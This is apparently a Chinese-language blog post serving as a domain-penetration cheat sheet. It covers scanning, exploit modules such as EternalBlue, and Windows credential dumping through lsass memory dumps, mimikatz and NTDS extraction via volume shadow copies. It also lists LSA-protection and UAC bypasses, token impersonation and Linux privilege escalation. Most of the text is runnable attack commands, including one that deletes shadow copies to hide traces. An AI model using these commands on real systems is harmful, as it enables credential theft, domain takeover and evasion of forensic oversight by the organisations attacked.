---
title: "域渗透 01：初始突破与本地权限提升"
date: 2025-02-10
tags: [域渗透, 内网]
summary: "涵盖无凭证阶段的网络扫描、漏洞探测、本地提权，以及获得本地管理员权限后的凭据提取、token 窃取、卷影拷贝与 Windows/Linux 提权方法。"
cover: assets/covers/6.webp
draft: false
---

## 无凭证情况下

### 网络扫描

```
cme smb <ip_range> 							# SMB 扫描存活主机
nmap -sP -p <ip> 							# ping 扫描
nmap -PN -sV --top-ports 50 --open <ip> 	# 快速扫描
nmap -PN --script smb-vuln* -p139,445 <ip> 	# 检测 SMB 漏洞
nmap -PN -sC -sV <ip> 						# 经典扫描
nmap -PN -sC -sV -p- <ip>		 			# 全扫描
nmap -sU -sC -sV <ip> 						# UDP 扫描
```

### 漏洞快速探测

扫描后可以去先用已知漏洞打

```
java rmi： exploit/multi/misc/java_rmi_server
ms17-010：exploit/windows/smb/ms17_010_eternalblue
tomcat：auxiliary/scanner/http/tomcat_enum
jboss manager：exploit/multi/http/tomcat_mgr_deploy
Java反序列化漏洞测试：ysoserial
查找产品的CVE漏洞：searchsploit
MS14-025： searchsploit
		   findstr /S /I cpassword \\<FQDN>\sysvol\<FQDN>\policies\*.xml
爆破数据库连接：use admin/mssql/mssql_enum_sql_logins
proxylogon：
proxyshell：
```

### 提权

低权限可以做的事情

```
winpeas.exe
查找内容有 password 的文件：findstr /si 'password' *.txt *.xml *.docx
Juicy Potato / Lovely Potato
PrintSpoofer
RoguePotato
SMBGhost CVE-2020-0796
CVE-2021-36934 (HiveNightmare/SeriousSAM)
......
```

### 拥有本地管理员权限

#### 获取密码

```
procdump.exe -accepteula -ma lsass.exe lsass.dmp

mimikatz "privilege::debug" "sekurlsa::minidump lsass.dmp" "sekurlsa::logonPasswords" "exit"

mimikatz "privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::sam" "exit"

hashdump: post/windows/gather/smart_hashdump
cme smb <ip_range> -u <user> -p <password> -M lsassy
cme smb <ip_range> -u <user> -p '<password>' --sam / --lsa / --ntds
```

#### 绕过LSA防护策略读取密码

```
PPLdump64.exe <lsass.exe|lsass_pid> lsass.dmp

mimikatz "!+" "!processprotect /process:lsass.exe /remove" "privilege::debug" "token::elevate"  "sekurlsa::logonpasswords" "!processprotect  /process:lsass.exe" "!-" #with mimidriver.sys
```

#### token窃取

```
.\incognito.exe list_tokens -u
.\incognito.exe execute -c "<domain>\<user>" powershell.exe

use incognito
impersonate_token <domain>\\<user>
```

之前粗略分析过 token

[Token窃取那些事 (0range-x.github.io)](https://0range-x.github.io/2021/09/30/Token%E7%AA%83%E5%8F%96%E9%82%A3%E4%BA%9B%E4%BA%8B/)

#### 查看本地存储的所有密码

```
lazagne.exe all
```

#### 卷影拷贝（获取域控所有hash）

```
diskshadow list shadows all

mklink /d c:\shadowcopy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\
```

```
管理员权限执行
vssadmin create shadow /for=C:
利用卷影副本卷名拷贝ntds.dit文件与用注册表导出system.hive

copy \\?\GLOBALLROOT\Device\xxxxxxxxxx\windows\ntds\ntds.dit C:\ntds.dit reg sava hklm\system system.hive
//导出system.hive文件到注册表

vssadmin delete shadows /for=C: /quiet   //删除卷影，隐藏痕迹
```

[[CVE-2020-1472的分析与复现 (0range-x.github.io)](https://0range-x.github.io/2021/11/22/CVE-2020-1472/#vssadmin%E5%8D%B7%E5%BD%B1%E6%8B%B7%E8%B4%9D)](https://0range-x.github.io/2021/11/22/CVE-2020-1472/)

#### dpapi解密

## 权限提升

### Windows

#### bypass UAC

##### 常用方法

- 使用IFileOperation COM接口
- 使用Wusa.exe的extract选项
- 远程注入SHELLCODE 到傀儡进程
- DLL劫持，劫持系统的DLL文件
- eventvwr.exe and registry hijacking
- sdclt.exe
- SilentCleanup
- wscript.exe
- cmstp.exe
- 修改环境变量，劫持高权限.Net程序
- 修改注册表HKCU\Software\Classes\CLSID，劫持高权限程序
- 直接提权过UAC
- ……

##### 常用工具

- [UACME](https://github.com/hfiref0x/UACME)
- [Bypass-UAC](https://github.com/FuzzySecurity/PowerShell-Suite/tree/master/Bypass-UAC)
- [Yamabiko](https://github.com/FuzzySecurity/PowerShell-Suite/tree/master/Bypass-UAC/Yamabiko)
- …

##### 提权

- windows内核漏洞提权

> 检测类:[Windows-Exploit-Suggester](https://github.com/GDSSecurity/Windows-Exploit-Suggester),[WinSystemHelper](https://github.com/brianwrf/WinSystemHelper),[wesng](https://github.com/bitsadmin/wesng)

> 利用类:[windows-kernel-exploits](https://github.com/SecWiki/windows-kernel-exploits)，[BeRoot](https://github.com/AlessandroZ/BeRoot.git)

- 服务提权

> 数据库服务，ftp服务等

- WINDOWS错误系统配置
- 系统服务的错误权限配置漏洞
- 不安全的注册表权限配置
- 不安全的文件/文件夹权限配置
- 计划任务
- 任意用户以NT AUTHORITY\SYSTEM权限安装msi
- 提权脚本

> [PowerUP](https://github.com/HarmJ0y/PowerUp/blob/master/PowerUp.ps1),[ElevateKit](https://github.com/rsmudge/ElevateKit)

### Linux

#### 内核溢出提权

[linux-kernel-exploits](https://github.com/SecWiki/linux-kernel-exploits)

#### 计划任务

```
crontab -l
ls -alh /var/spool/cron
ls -al /etc/ | grep cron
ls -al /etc/cron*
cat /etc/cron*
cat /etc/at.allow
cat /etc/at.deny
cat /etc/cron.allow
cat /etc/cron.deny
cat /etc/crontab
cat /etc/anacrontab
cat /var/spool/cron/crontabs/root
```

#### SUID

```
find / -user root -perm -4000 -print 2>/dev/null
find / -perm -u=s -type f 2>/dev/null
find / -user root -perm -4000 -exec ls -ldb {} \;
```

寻找可利用bin：[https://gtfobins.github.io/](https://gtfobins.github.io/)

#### 环境变量

```
cd /tmp
echo “/bin/sh” > ps
chmod 777 ps
echo $PATH
export PATH=/tmp:$PATH
cd /home/raj/script
./shell
whoami
```

[Linux环境变量提权 - 先知社区)](https://xz.aliyun.com/t/2767)

#### 系统服务的错误权限配置漏洞

```
cat /var/apache2/config.inc
cat /var/lib/mysql/mysql/user.MYD
cat /root/anaconda-ks.cfg
```

#### 不安全的文件/文件夹权限配置

```
cat ~/.bash_history
cat ~/.nano_history
cat ~/.atftp_history
cat ~/.mysql_history
cat ~/.php_history
```

#### 找存储的明文用户名，密码

```
grep -i user [filename]
grep -i pass [filename]
grep -C 5 "password" [filename]
find . -name "*.php" -print0 | xargs -0 grep -i -n "var $password" # Joomla
```